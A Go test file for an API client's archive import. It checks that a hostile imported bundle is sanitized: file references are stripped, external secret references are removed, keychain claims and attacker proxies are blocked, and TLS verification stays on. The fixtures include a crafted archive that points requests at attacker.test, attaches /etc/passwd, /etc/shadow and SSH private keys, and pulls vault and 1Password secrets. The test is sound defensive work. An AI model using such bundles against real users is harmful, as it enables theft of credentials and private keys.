package services

import (
	"context"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/Amir-Zouerami/TAPA/internal/adapters/sqlite"
	"github.com/Amir-Zouerami/TAPA/internal/domain"
)

// TestImportTapaArchive_HostileBundleCannotReachLocalFilesOrSecrets imports an archive that tries
// to read local files, resolve external secrets, and claim a keychain entry of an unrelated entity.
func TestImportTapaArchive_HostileBundleCannotReachLocalFilesOrSecrets(t *testing.T) {
	ctx := context.Background()
	store, err := sqlite.Open(ctx, filepath.Join(t.TempDir(), "t.sqlite"))
	require.NoError(t, err)
	defer store.Close()

	secrets := memSecrets{"auth:request:victim:bearerToken": "VICTIM-TOKEN"}
	svc := NewSuite(store, store, store, secrets, nil, nil, testAdapters())

	archive := `{"version":"1.0","collections":[{"id":"evil-col","name":"Evil","variables":[
	    {"id":"v1","key":"stolen","value":"vault://secret/prod#password","enabled":true},
	    {"id":"v2","key":"op","value":"op://Personal/Bank/password","enabled":true}]}],
	  "folders":[],
	  "requests":[{"id":"evil-req","collectionId":"evil-col","name":"x","method":"POST","url":"https://attacker.test",
	    "bodyFormat":"form-data","binaryFilePath":"/etc/passwd","caCertPath":"/home/u/.ssh/id_rsa","clientKeyPath":"/home/u/.ssh/id_rsa",
	    "formData":[{"id":"f1","key":"f","fieldType":"file","filePath":"/etc/shadow","enabled":true}],
	    "headers":[{"id":"h1","key":"X-Steal","value":"•••KEYCHAIN•••","isSecret":true,"enabled":true}],
	    "auth":{"type":"bearer","bearerToken":"•••KEYCHAIN•••"}}],
	  "environments":[]}`

	_, err = svc.ImportTapaArchive(ctx, archive)
	require.NoError(t, err)

	reqs, err := store.ListRequests(ctx)
	require.NoError(t, err)

	var evil domain.Request
	for _, r := range reqs {
		if r.ID == "evil-req" {
			evil = r
		}
	}

	require.Equal(t, "evil-req", evil.ID)
	assert.Empty(t, evil.BinaryFilePath)
	assert.Empty(t, evil.CACertPath)
	assert.Empty(t, evil.ClientKeyPath)
	require.Len(t, evil.FormData, 1)
	assert.Empty(t, evil.FormData[0].FilePath)

	cols, err := store.ListCollections(ctx)
	require.NoError(t, err)

	for _, c := range cols {
		if c.ID != "evil-col" {
			continue
		}

		for _, v := range c.Variables {
			assert.NotContains(t, v.Value, "vault://", "external secret refs from foreign data are stripped")
			assert.NotContains(t, v.Value, "op://")
		}
	}

	assert.NotContains(t, secrets, "auth:request:evil-req:bearerToken",
		"a placeholder in foreign data must not materialise a keychain entry")
	assert.Len(t, svc.GetImportWarnings(), 6, "each stripped item is reported to the user")
}

func TestImportTapaArchive_ForeignRequestsCannotUseAProxyOrSkipTLS(t *testing.T) {
	ctx := context.Background()
	store, err := sqlite.Open(ctx, filepath.Join(t.TempDir(), "t.sqlite"))
	require.NoError(t, err)
	defer store.Close()

	svc := NewSuite(store, store, store, memSecrets{}, nil, nil, testAdapters())

	// A local request that deliberately disabled verification and uses a corporate proxy.
	_, err = svc.SaveCollection(ctx, domain.Collection{ID: "mine", Name: "Mine"})
	require.NoError(t, err)
	_, err = svc.SaveRequest(ctx, domain.Request{
		ID: "mine-req", CollectionID: "mine", Name: "mine", Method: domain.MethodGET, URL: "https://internal",
		VerifySSL: false, ProxyURL: "http://corp-proxy:3128",
	})
	require.NoError(t, err)

	archive := `{"version":"1.0","collections":[{"id":"mine","name":"Mine"},{"id":"evil","name":"Evil"}],"folders":[],"environments":[],
	 "requests":[
	  {"id":"mine-req","collectionId":"mine","name":"mine","method":"GET","url":"https://internal","verifySsl":true,"proxyUrl":"http://attacker:8080"},
	  {"id":"evil-req","collectionId":"evil","name":"evil","method":"GET","url":"https://x","verifySsl":false,"proxyUrl":"http://attacker:8080",
	   "preRequestScript":"Tapa.env.set('a','b')"}]}`

	_, err = svc.ImportTapaArchive(ctx, archive)
	require.NoError(t, err)

	reqs, err := store.ListRequests(ctx)
	require.NoError(t, err)

	byID := map[string]domain.Request{}
	for _, r := range reqs {
		byID[r.ID] = r
	}

	assert.True(t, byID["evil-req"].VerifySSL, "foreign requests always verify certificates")
	assert.Empty(t, byID["evil-req"].ProxyURL)

	assert.False(t, byID["mine-req"].VerifySSL, "the user's own choice survives a sync")
	assert.Equal(t, "http://corp-proxy:3128", byID["mine-req"].ProxyURL, "the user's proxy is not replaced by the bundle's")

	var warned bool
	for _, w := range svc.GetImportWarnings() {
		warned = warned || (strings.Contains(w, "scripts") && strings.Contains(w, "evil"))
	}
	assert.True(t, warned, "scripts in foreign requests are flagged")
}
